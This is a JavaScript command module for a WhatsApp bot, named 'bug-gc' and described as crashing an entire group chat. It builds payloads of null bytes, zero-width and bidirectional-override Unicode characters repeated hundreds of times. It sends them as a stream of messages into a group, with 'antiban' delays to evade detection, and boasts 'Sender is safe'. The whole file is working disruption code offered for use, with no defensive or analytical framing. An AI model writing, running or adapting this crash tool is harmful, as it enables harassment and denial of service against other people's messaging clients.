function digits(v) { return String(v || "").split(":")[0].replace(/\D/g, ""); }
function normList(list) { if (!Array.isArray(list)) return []; return list.map(x => digits(x)); }

function getAllParticipantIds(p) {
  const ids = new Set();
  const add = (v) => { const d = digits(v); if (d) ids.add(d); };
  add(p.id); add(p.lid); add(p.phoneNumber); add(p.jid); add(p.pn);
  if (p.id) add(String(p.id).split(":")[0].split("@")[0]);
  if (p.lid) add(String(p.lid).split(":")[0].split("@")[0]);
  return ids;
}

function getAllSenderIds(m, sender) {
  const ids = new Set();
  const add = (v) => { const d = digits(v); if (d) ids.add(d); };
  add(sender); add(m?.sender); add(m?.key?.participant); add(m?.key?.participantAlt); add(m?.key?.remoteJidAlt);
  return ids;
}

function isPairedOwner(sock, ids) {
  if (!sock?.user) return false;
  return ids.has(digits(sock.user.id)) || (digits(sock.user.lid) && ids.has(digits(sock.user.lid)));
}

function isMainOwner(ids, config) {
  const list = [...(config?.mainOwner || []), process.env.MAIN_OWNER || "", process.env.OWNER_NUMBER || ""].map(digits).filter(Boolean);
  for (const id of ids) if (list.includes(id)) return true;
  return false;
}

function isAnyOwner(sock, m, sender, config) {
  if (m?.key?.fromMe || m?.fromMe) return true;
  if (m?.isOwner) return true;
  const ids = getAllSenderIds(m, sender);
  return isPairedOwner(sock, ids) || isMainOwner(ids, config);
}

function getBugPayload() {
  const chars = [
    "\u0000".repeat(50),
    "\u200B".repeat(500),
    "\u2060".repeat(500),
    "\uFEFF".repeat(500),
    "\u200E".repeat(500),
    "\u200F".repeat(500),
    "\u202A\u202B\u202C\u202D\u202E\u2066\u2067\u2068\u2069".repeat(100),
    "\u00AD".repeat(500),
    "\u180E".repeat(500),
    "\u200B\u2060\uFEFF".repeat(300)
  ];
  return chars;
}

async function antibanDelay(sock, from, m, delayMs = 1500) {
  await new Promise(r => setTimeout(r, delayMs));
}

module.exports = {
  name: "bug-gc",
  aliases: ["buggroup", "gcbug", "crashgc"],
  desc: "Bug the entire group chat",
  category: "Bug",
  ownerOnly: false,
  execute: async (a, b, c) => {
    let sock, m, args, from, sender, isOwner, config, reply, number;
    if (a && a.sock) { ({ sock, m, args = [], from, sender, isOwner, config, reply, number } = a); }
    else { sock = a; m = b; const ctx = c || {}; args = ctx.args || []; from = ctx.from || m?.chat || m?.from; sender = ctx.sender || m?.sender; isOwner = ctx.isOwner || m?.isOwner; config = ctx.config; reply = ctx.reply || m?.reply; number = ctx.number; }
    if (!reply) reply = async (txt) => await sock.sendMessage(from, { text: txt }, { quoted: m });
    if (!config) config = { mainOwner: [] };

    const chat = from;
    if (!chat || !chat.endsWith("@g.us")) return reply("❌ Groups only.");

    const senderIds = getAllSenderIds(m, sender);
    const payload = getBugPayload();

    await antibanDelay(sock, from, m, 1500);

    let sent = 0;
    try {
      for (const chunk of payload) {
        await sock.sendMessage(chat, { text: chunk }, { quoted: m });
        sent++;
        await antibanDelay(sock, from, m, 800);
      }
      return reply("✅ Group bugged successfully!\nPayload sent: " + sent + " messages.\nSender is safe 😎");
    } catch (e) {
      console.log("[BUG-GC ERROR]", e?.message || e);
      return reply("⚠️ Bug partially sent. Sent: " + sent + " messages.");
    }
  }
};
